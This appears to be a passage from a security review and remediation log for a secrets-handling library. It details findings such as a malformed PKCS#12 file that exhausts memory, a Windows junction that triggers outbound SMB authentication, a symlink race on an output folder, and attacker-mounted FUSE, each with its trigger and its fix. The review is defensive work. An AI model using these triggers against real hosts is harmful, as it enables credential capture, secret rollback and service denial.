**Who:** whoever supplies a PKCS#12 file: a certificate file (at most 4 MiB) or a Vault store (at
most 1 MiB). No password needed.

**Trigger:**
- Nested: PFX → ContentInfo → `[0]` → a constructed OCTET STRING holding about 128 constructed
  OCTET STRINGs, each holding 4,096 empty primitives (`04 00`). A 1 MiB file gives about 524,000
  segments, each kept as a `Buffer` until the join; 4 MiB gives about 2.1 million.
- Indefinite: `30 80`, about 2 million `04 00`, then `00 00`. `der.read` (the first line of
  `readPkcs12`) builds and discards about 2 million elements before `children()` refuses.

**Impact (estimated):** the nested shape, roughly 60–80 MB of heap at 1 MiB and 250–300 MB at
4 MiB, plus synchronous CPU, about half of H2's original. The indefinite shape keeps no heap, but
likely keeps H2's CPU cost (about 2 s per 4 MiB).

**Fix:** give `octets` a total segment budget (or sum the lengths in one pass and copy without a
`Buffer` per segment), and apply `MAX_CHILDREN` in `readAt`'s indefinite-length loop. Add tests for
both shapes.

#### L20. `Thumbprint` on a trust-only file pins only the first certificate

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): decision D11. With `Thumbprint` and no key, the loader drops the rest of the file, so `chain` is empty and `createSecureContext` trusts only the pinned certificate; the README says so. Tested with a TLS handshake. The .NET loader returns a single certificate, so there is no difference to record there.

**Where:** `packages/options-certificate/src/loader.ts:143`; `src/loaded.ts:347-350, 390`;
`README.md:71-75`.

**Mechanism.** The pin is checked against `loaded.certificate.raw`, but `createSecureContext`
trusts the leaf and the whole chain as `ca`. The other certificates in a PEM bundle or PKCS#12
become trust anchors unpinned.

**Who:** a writer of the trusted file, so this is a semantics or documentation gap rather than an
attack. The README says the pin "takes only that one".

**Fix:** with `Thumbprint` and no key, trust only the pinned certificate, or say in the README that
the rest of the file is trusted too.

#### L21. Windows: links on the path are still followed before the trust check

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`; not yet run on Windows): `fullPath()` checks the path's form (a UNC path is refused without a drive-type call) before and after expanding short names. The pre-open walk stops at a missing folder with `ENOENT` and nothing is opened. New `verifyTrustedLocationSync(path, trust, kind)` runs the add-on's folder walk (and, for a file, its attribute check) without following links; `JsonSecretsFileReadOnlyCache` (constructor and every `signatureOf`), `FilePerSecretCache` and the Vault CA directory call it before any Node `fs` call on the path. Tested with a fake add-on.

L10's fix promises that a symbolic link or a junction to `\\host\share` on the path is refused with
no SMB connection. Three places break that:

- **Callers `stat` by path first**, with Node `fs`, which follows reparse points and passes no
  `SECURITY_SQOS` flags:
  - `packages/cache-jsonsecretsfile/src/cache.ts:130` (`statSync(this.filePath)`) and `:320`
    (`stat(path)` in `signatureOf`, before every load);
  - `packages/cache/src/filepersecret.ts:115`;
  - `packages/integration-hashicorpvault/src/tls.ts:259, 268` (`readdirSync(directory)`, then
    `statSync` on every entry, before `readTrustedFileSync`).
- **`fullPath()` calls `GetLongPathNameW` before `verifyPathForm`** when the path holds `~`
  (`packages/securefile/src/trustedfile.ts:365-367`). A configured UNC path or a link component is
  contacted before it is refused, contradicting `windows.ts:11-12`.
- **The pre-open walk stops silently at a missing folder** (`trustedfile.ts:318, 322`). A default
  `C:\` lets Authenticated Users create folders, so a missing first-level folder can be created as
  a junction between the walk and `CreateFileW`. `windows.ts:16-17` documents this race.

**Who:** as L10: a local account that can create an entry in a folder on the configured path, or
in the CA directory.

**Impact:** outbound SMB authentication as the service account (NetNTLM capture or relay). No
content is trusted; the read is still refused.

**Status:** ordering code-traced; *unconfirmed* on Windows.

**Fix:** replace the callers' `stat`s with the add-on's attribute call (or drop them and let
`readTrustedFile` answer), and run `verifyPathForm` on the path as given before expanding short
names.

#### L22. The pipeline's output-folder check can be passed through a symbolic link above the folder

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): on Linux and macOS `prepareFolder` walks from `/` with `lstat`, creating a missing folder only after its parent passes; a link above the folder must be owned by root or this account, and its `realpath` is checked from `/` down. The docstring and comment are corrected. Tested on macOS, and as root in a Debian container (`protected_symlinks=1`), where a link `lchown`ed to uid 1 is refused.

**Where:** `packages/pipeline/src/writer.ts:544-572` (`prepareFolder`, `checkFolderStatus`);
`:204-205` (docstring).

```ts
await mkdir(folder, { recursive: true, mode: SECRET_FOLDER_MODE });
...
for (let child = resolve(folder), parent = dirname(child); parent !== child; ...) {
  checkFolderStatus(parent, await stat(parent), account);
}
```

**Mechanism.**
- The walk is over the lexical path (`resolve`, not `realpath`), and each parent is `stat`ed, which
  follows links. A link's own owner is never checked, nor the real parents of its target.
- A sticky parent returns early.
- `mkdir -p` runs through any link before any check.

**Who:** another local account on the host running the pipeline (a shared CI runner, say) that can
create entries in a sticky, world-writable folder such as `/tmp`.

**Trigger:**
1. The operator calls `writeProtectedSecretFiles('/tmp/out/secrets')`, and `/tmp/out` doesn't exist
   yet.
2. The attacker has pre-created `/tmp/out` as a symlink to a folder the victim owns, so every check
   passes.
3. Because they own the link, they re-point it after the check to a folder of their own that holds
   `secrets/`. The temporary file, rename or link then land there.

**Impact:**
- The attacker receives name-bound ciphertext (already mode 0644).
- They can withhold the output, or swap in older ciphertext of the same names, rolling back a
  rotated secret.
- They can make the files land in a victim-owned folder of their choosing, but can't choose the
  content.

**Limits:** Linux with `fs.protected_symlinks=1` (the usual default) refuses to follow another
account's link in a sticky folder, so the `/tmp` variant is realistic mainly on macOS, or with that
setting off. *Unconfirmed* on a host.

**Documented?** Contradictory. The comment at 536-543 says the folders above are "held to the same
rule". The public docstring at 204-205 still says "Only the folder itself is checked".

**Fix:** `lstat` each component and refuse links not owned by root or this account (or walk the
`realpath`), then correct the docstring.

#### L23. FUSE: an attacker-mounted filesystem passes the trusted-file checks

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`; not yet run against a real user FUSE mount): decision D12. `verifyLocalFilesystem` refuses, with `EPERM`, the file or any folder above it whose `statfs` type is FUSE unless its mount (found in `/proc/self/mountinfo` by `st_dev` and the longest mount point) has `user_id=0`; a mount that can't be found is refused. Tested with mountinfo fixtures, and against the real mountinfo in a Debian container. The `lstat` hang isn't closed: `resolveTrusted`'s walk runs before the filesystem check, so a user FUSE daemon that never answers can still stall it; the README says to keep trusted files off FUSE you don't control.

**Where:** `packages/securefile/src/unix.ts:284-287` (FUSE isn't in `NETWORK_FILESYSTEMS`);
`src/trustedfile.ts:457-465`.

**Who:** a local account that owns a directory on the configured path, on a host with
`user_allow_other` set, or code running as the service's own uid (which the trust model treats as
untrusted).

**Trigger:** they `fusermount` over their directory. The mount root and everything below it can
report uid 0, mode 0644 and no ACL.

**Impact:**
- `resolveTrusted`, `verifyLocalFilesystem` and the open all pass, and attacker-chosen bytes are
  returned as trusted. Without FUSE, the same path is refused for its owner.
- The FUSE daemon can leave an `lstat` unanswered. `lstatSync` runs on the main thread, so the
  process hangs.

**Limits:** it can't reach a correctly placed, root-owned path, because `fusermount` needs the mount
point to be the user's own.

**Documented?** L14 records FUSE as allowed deliberately, but with no attacker-mounted scenario.

**Status:** resolve logic code-traced; `fusermount` semantics *unconfirmed*.

**Fix:** refuse FUSE (`0x65735546`) at or above the file unless the mount's owner is root (from
`/proc/self/mountinfo`'s `user_id=`), or record the decision against this scenario.

#### L24. A key superseded by `KeyRing.add` is never retired

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): `KeyRing.add` calls `Rotation.superseded(previous, now)` when it supersedes a version, which stamps an ephemeral one and schedules its retirement; tested with scheduled rotation disabled.

**Where:** `packages/dek/src/keyring.ts:91` (`KeyRing.add`), `:351` and `:394-398`.

```ts
if (version !== current && !this.supersededAt.has(version)) this.supersededAt.set(version, now);
```

**Mechanism.** `supersededAt` is stamped in `#rotateOnce`, or by the first `retire` after. `retire`
is called only from a rotation, or from a timer that an earlier `retire` set.

**Trigger:** the application calls the public `KeyRing.add(higher, key)` on a ring whose current
key is ephemeral.

**Impact:**
- With `disableEphemeralKeyRotation`, nothing ever calls `retire`, so the superseded key stays
  registered and decryptable until the process exits.
- With rotation on, its retention starts at the next scheduled rotation: up to interval + retention,
  L5's original behaviour.

**Who:** an in-process caller using the public API; there is no outside attacker.

**Documented?** It contradicts the doc comment above `retire` (378-383): "with scheduled rotation
disabled as well".

**Fix:** have `KeyRing.add` tell the rotation when it supersedes a key, stamping the time and
calling `#scheduleRetirement`.

#### L25. "Refuse to move latest backwards" passes on any registry error

- [x] Fixed (2026-12-22, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md); not yet run on GitHub): every package in the publish order is checked, an E404 alone means "not on the registry yet", and any other `npm view` failure stops the run.

**Where:** `.github/workflows/release.yml:333-343`.

```bash
current="$(npm view "$first" dist-tags.latest 2>/dev/null || true)"
...
if (!current) process.exit(0);
```

**Mechanism.** Any registry or network error looks the same as a new package, and skips the guard.
Only the first package in the order is consulted.

**Impact:** a lower version dispatched from main during a registry error moves `latest` back on all
22 packages.

**Who:** needs the maintainer's dispatch and a matching version on main.

**Fix:** treat only `E404` as absent, and fail on any other error.

#### L26. The recommended check command installs floating tool versions

- [x] Fixed (2026-12-22, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md)): `check.sh` and the README give `npx -y -p node@22.24.0 -p npm@10.9.11` (checked to install those versions) and recommend `nvm use` first.

**Where:** `scripts/check.sh:14, 41, 48, 89`; `README.md:771`.

```bash
npx -y -p node@22 -p npm@10 -c scripts/check.sh
```

**Impact:** it installs whatever `node@22.x` and `npm@10.x` are current, without a prompt and with
their install scripts, then runs the suite. That happens on developer and native-test hosts that
hold provisioned test keys.

**Who:** someone who compromises the npm `node` wrapper package or an npm 10.x release. CI uses
`setup-node` and isn't affected.

**Fix:** pin exact versions in the advice, or point at `setup-node`/nvm instead.

#### L27. Windows test provisioning merges into a pre-existing test folder's ACL

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`; not yet run on Windows): an existing test folder owned by anyone but SYSTEM, Administrators, TrustedInstaller or the test account is refused. Any other existing folder is deleted by handle, without following links, and made again with `New-ProtectedFolder`. The result is then checked: owned by Administrators, no inherited ACEs, and exactly the three grants. Nothing is merged with `icacls` any more. `Set-Acl` and `icacls /reset /T` weren't used because they act through a path and could follow a link the test account planted. The header now matches. The script parses in PowerShell 7.

**Where:** `packages/native-interop/scripts/provision-windows-test-key.ps1:651-657`.

```powershell
if ($null -eq (Get-EntryAttributes $testFolder)) { New-ProtectedFolder $testFolder $testGrants }
Invoke-Icacls $testFolder /L /inheritance:r /grant:r '*S-1-5-18:(OI)(CI)F' '*S-1-5-32-544:(OI)(CI)F' "*$($testSid.Value):(OI)(CI)F"
Invoke-Icacls $testFolder /L /setowner '*S-1-5-32-544'
```

**Mechanism.** `/inheritance:r` removes only inherited ACEs, and `/grant:r` replaces explicit grants
only for the three SIDs named. An explicit ACE for any other SID survives, and nothing below the
folder is reset.

**Who:** an account that can create an entry in the key-file root. The script accepts create-only
access for `HkdfGuardDeployers` (lines 278-287), so another deployer.

**Trigger:** the attacker pre-creates `<root>\<victim>-tests` with `attacker:(OI)(CI)F`, or wins the
gap between line 651 and `New-ProtectedFolder`. The administrator then runs the script.

**Impact:** the folder ends up owned by Administrators, so it looks script-made, while the attacker
keeps full control of the test key files. Test-only, and the attacker is already a deployer the
production model trusts.

**Documented?** No: it contradicts the comment at 654-655 ("nobody else anything") and the header at
13-16.

**Status:** script code-traced; `icacls` semantics *unconfirmed*.

**Fix:** refuse a pre-existing folder not owned by a trusted SID, or replace the whole DACL (a
protected `Set-Acl`) instead of merging into it.

### Hardening

- [ ] **H15. Smaller items from the second review.** Every item but "to check on the platforms" is fixed or documented (2026-12-23, phase 6); those wait for the Windows and macOS sessions.
  - `withSpan` can run the operation twice (`packages/diagnostics/src/telemetry.ts:109-118`). If a
    tracer calls its callback later rather than synchronously, the operation runs untraced at once
    and again when the tracer calls `traced`. A late second `decrypt` writes plaintext into a
    `result` buffer the caller may already have wiped or reused. This breaks the OpenTelemetry
    contract, so it is speculative. Fix: a `started` flag that makes `traced` a no-op after the
    fallback. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** once the fallback has run the operation untraced, a late `traced` only ends its span; tested with a tracer that calls back after `startActiveSpan` returns.
  - The PKCS#12 budget comment (`packages/abstractions/src/internal/pkcs12.ts:36-41`) says "a few
    seconds at worst". By H1's timings (3.3–5.7 µs a hash), 2,400,000 blocks is about 8–14 s of
    blocked event loop. A no-password trust-only file costs two candidates × 600,000 SHA-512
    iterations, about 7 s, before any MAC check. Correct the comment, or lower the caps. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** the comment gives these figures and advises reading such files off the hot path; the caps are unchanged.
  - A latent over-read of up to 4 bytes in `security_descriptor`
    (`packages/native-interop/native/hkdfguard_native.c:1355-1360`): `Mask` is read before the ACE
    type is examined, so a header-only ACE last in the DACL is read past. Reaching it needs
    `WRITE_DAC` on the install folders (an administrator), and the value goes only to
    `winVerifyTrustedOnly`, which refuses unknown ACE types. Fix: check
    `header->AceSize >= sizeof(ACE_HEADER) + sizeof(ACCESS_MASK)` first. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`; not yet run on Windows):** an ACE too short for its mask, or for the SID its type carries (`IsValidSid` and the length its sub-authority count gives), refuses the descriptor. Compiles with mingw-w64 `-Wall -Wextra -Werror` (with `-Wno-missing-field-initializers` for older code this mingw flags) and with gcc for Linux.
  - Vault request headers are built on a plain `{}` (`packages/integration-hashicorpvault/src/client.ts:801-805`).
    `HEADER_NAME` admits `constructor`, `toString` and `__proto__`, so an inherited value is sent or
    the prototype replaced. Not security-relevant on its own. Fix: `Object.create(null)`. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** in `#sendOnce` and `vaultHeaders`; tested with custom headers named `constructor` and `toString`.
  - The Azure pipeline writer reads any 404 as missing (`packages/pipeline-azurekeyvault/src/writer.ts:122`);
    the cache requires `error.code === 'SecretNotFound'`. A proxy's 404 becomes
    `SecretsNotFoundError` instead of the transport fault. It fails closed. Fix: match the cache. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** only `SecretNotFound` is missing; tested with a 404 of another code.
  - The AWS cache skips its name check when a retry ends in not-found
    (`packages/cache-awssecretsmanager/src/cache.ts:106-113`). If a first attempt's 2xx body was
    captured, something outside the capture then failed retryably, and the second attempt answered
    `ResourceNotFoundException`, the captured value is cached without the `answered !== name` check.
    Only the store could arrange this. Fix: return "missing" only when nothing was captured. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** not-found after a capture rejects with `InvalidSecretDataError`; tested with a client that captures a 200 and then fails not-found.
  - `NEVER_TRUSTED` (`packages/securefile/src/windows.ts:69-106`) still lacks S-1-18-2 (service
    asserted identity, held by every service logon) and S-1-3-1 (Creator Group). `28109ce` added
    S-1-18-1 and S-1-5-10, which this review also found. As with H14, this matters only if an
    administrator lists one. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** both added, with tests.
  - macOS: `/Library` and `/Library/Application Support` are accepted when root-owned and writable by
    `admin` or `wheel`, with no sticky bit (`packages/native-interop/src/macpolicy.ts:22-23, 87`). An
    `admin` member could rename `HkdfGuard` aside between verification and `dlopen`;
    `macVerifyLoadedImage` compares only the path, and `macVerifyMappedImage` only the version and
    dependency names. Documented (check 2 in the header). Whether stock macOS makes those folders
    group-writable is *unconfirmed*. Fix, if wanted: require the sticky bit or no group write. **Checked (2026-12-23) on macOS 27.3 (26C62):** stock `/Library` (root:wheel), `/Library/Application Support` and `/Users` (root:admin) are `drwxr-xr-x` with no ACL entries, so none is group-writable; D15 stands. **Fixed (2026-12-23, phase 6 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `099b99e`):** decision D15, documented in `macpolicy.ts`'s check 2; no code change.
  - To check on the platforms (no trigger established):
    - Windows: `windows_group_matches` (`hkdfguard_certificate.c:304-323`) fails every operation if
      a third-party KSP doesn't implement `NCRYPT_ALGORITHM_GROUP_PROPERTY`: fail-closed, but an
      availability regression.
    - Windows: whether an oplock can be taken on a handle opened with only `FILE_READ_ATTRIBUTES`,
      which listing the parent folder grants. If so, L9's "limit who may read the file" isn't enough.
    - Windows: a long path reported as `ERROR_PATH_NOT_FOUND` becomes `ENOENT`, which the caches read
      as "no value". Not attacker-controlled.
    - macOS: `SecItemCopyMatching` in `copy_items` (`hkdfguard_certificate.c:895-925`) runs without
      `interaction_off()`. Confirm that an identity search on a locked keychain can't prompt.
      **Checked (2026-12-23, macOS 27.3):** with interaction off, the add-on's query on a locked
      file keychain returned its identity and certificate at once (status 0, about 2 ms), so listing
      references needs no unlock. `copy_items` now turns interaction off anyway, like every other
      keychain call there. The add-on's tests, which read the login keychain, pass.
    - macOS: the `kSecMatchSearchList` confinement was confirmed for certificates only; confirm it
      for an identity's key too. **Confirmed (2026-12-23, macOS 27.3):** keychain A held only a
      certificate, and B held that certificate and its private key. The add-on's identity query on A
      found no identity, with B off the search list and with B on it. The same query on B found the
      identity, and its key was in B.

### Fixes from the first review checked and found correct

M1, LM1 (`parseCertificate`, and the Vault half), LM2 (apart from L17), L1 (apart from L15), L2,
L3, L4, L6, L7, L8, L11, L12, L13, H3, H4, H5, H6, H7, H8, H10, H11, H12, H13 and the H14 items, by
reading. M2's code is right; its gate is still the GitHub settings below.

### Found sound in the second review

- **AEAD and keys:** unchanged ground from the first review; `keyring.ts`'s rotation, early
  rotation and retirement are serialised, and `close()` leaves no use after close.
- **Template resolution after M1:** a plain source's value is never decrypted in `#locate` and is
  inserted verbatim; the reader and resolver share escape and position logic.
- **SDK capture binding:** AWS on the command's own stack, Azure through `AsyncLocalStorage`,
  Google through a per-call deserializer; no concurrent call's body can be captured.
- **Azure changes (`101afd4`):** `checkVaultUrl`, `disableChallengeResourceVerification` refused,
  `withoutValue` on every non-200, and `perRetry` placement checked against the installed SDK.
- **The three add-ons:** no memory-safety bug beyond the latent over-read in H15. Lengths capped
  before casts, inputs copied before queuing, outputs re-validated and wiped, every external
  type-tagged, every promise settled, no N-API call off the main thread.
- **Library loading:** the add-on's signatures match all three native libraries' headers; no
  use-after-unmap with in-flight async work.
- **Release workflow:** `workflow_dispatch` only; the version reaches bash through `env:` and an
  anchored regex; `id-token` only in `attest` and `publish-npm`, which run no repository or
  lockfile code; action SHAs match their tags; the pinned npm's integrity matches the registry's.

---

## Needs checking outside the repo

These couldn't be read from the working tree and decide the severity of M2:

- [ ] `release` environment: required reviewers, self-review prevented, deployment branch/tag rule,
  admin bypass off. **Partly checked (2026-12-22):** one required reviewer, the maintainer, who also
  starts releases. With one reviewer, self-review can't be prevented, so the gate stops a release
  started by anyone else (another collaborator, a leaked token) but not one from the maintainer's
  own account. Accepted for a single-maintainer project. Still to confirm: deployment limited to
  `main`, and admin bypass off.
- [x] Tag ruleset for `v*`. **Set (2026-12-22).** The GitHub Actions app must be on its bypass
  list, since the `github-release` job creates the tag; otherwise that job fails after npm has
  published.
- [ ] No `NPM_TOKEN` secret left in the repo or environment; the old npm automation token revoked.
- [ ] Each npm package's trusted-publisher record, and "disallow tokens" set.
- [ ] Ownership and 2FA policy of the `@runsecure` npm scope.
- [ ] Run `npm audit --omit=dev` and `npm pack --dry-run` on a host with Node 22 and npm 10. The
  review used OSV, which returned no advisories for any of the 163 locked third-party versions.

---

## Found sound

Recorded so the same ground isn't re-reviewed.

- **AEAD:**
  - 12-byte random nonce per encryption, no counters.
  - Tag length pinned to 16 on both cipher and decipher.
  - Length checked before slicing; plaintext released only after `final()`.
  - The ChaCha20-Poly1305 key is derived separately from the AES key.
  - AAD is a single prefixed purpose, so there is no concatenation ambiguity.
- **`enc::v<version>::<base64>`:** canonical version regex within int32 range; strict, canonical
  padded base64 (Node's lenient `Buffer.from` is never relied on); length capped before any work.
- **Key ring:**
  - No use-after-close; versions are monotonic.
  - The 596 h interval fits a 32-bit timer.
  - The encryption budget is exact and counted before encrypting.
  - DEKs come from `randomFillSync` and are wiped on close.
- **README claims:** "no public API accepts a DEK" and "no package that handles key file paths
  imports `fs`" hold. Test hooks aren't in any `exports` map, and test files, test-support code,
  fixtures and test keys don't ship.
- **Native add-ons:** no memory-safety bug found beyond L13.
  - Lengths are capped before int32 casts.
  - Async inputs are copied, and outputs re-validated and wiped.
  - No uninitialised memory reaches JS.
- **Library loading:** verify-then-load by absolute path on every platform.
  - Linux: environment checks, `ld.so --list` with a trusted interpreter, and a post-load DT_NEEDED
    walk.
  - macOS: signature requirement pinned to team and identifier.
  - Windows: signer pinned by root and EKU, `LOAD_LIBRARY_SEARCH_SYSTEM32`, and
    `/DEPENDENTLOADFLAG:0x800`.
- **Trusted files:**
  - Unix: a component-by-component walk from `/`, with links followed only from trusted places.
  - POSIX, macOS and Windows ACLs are evaluated correctly.
  - `ENOENT` is answered only from a trusted place.
  - Every caller reads content only through `readTrustedFile`.
- **Parsers:** DER (depth 32, 4-byte lengths, no trailing data), PEM, the JSON reader (depth 64, no
  object building), the protobuf reader and the ELF, PE and Mach-O readers are all bounds-checked.
  PKCS#12 verifies the MAC in constant time, requires integrity when a password is given, and refuses
  RC2, RC4 and PBMAC1.
- **Vault transport:**
  - https is required.
  - `rejectUnauthorized` is set explicitly, so `NODE_TLS_REJECT_UNAUTHORIZED` has no effect.
  - The token never appears in a URL, log or exception.
  - No header injection.
  - Bodies are capped.
  - Cache and pipeline names are restricted to `[A-Za-z0-9._-]` segments and never follow redirects.
- **Cloud caches:**
  - No global hooks.
  - A per-call capture object, with the answer's name checked against the request.
  - Strict name rules per provider.
  - Bodies are capped.
  - Writers are read-only against the stores, never see the DEK, and `tar.ts` only creates archives.
- **Supply chain:**
  - Actions pinned to full SHAs.
  - No `pull_request_target`.
  - Least-privilege `permissions`.
  - Every `${{ }}` reaches the shell through `env:`.
  - `npm ci --ignore-scripts`.
  - Lockfile entries all from the npm registry with sha512 integrity.
  - No real credentials in the tree or history.
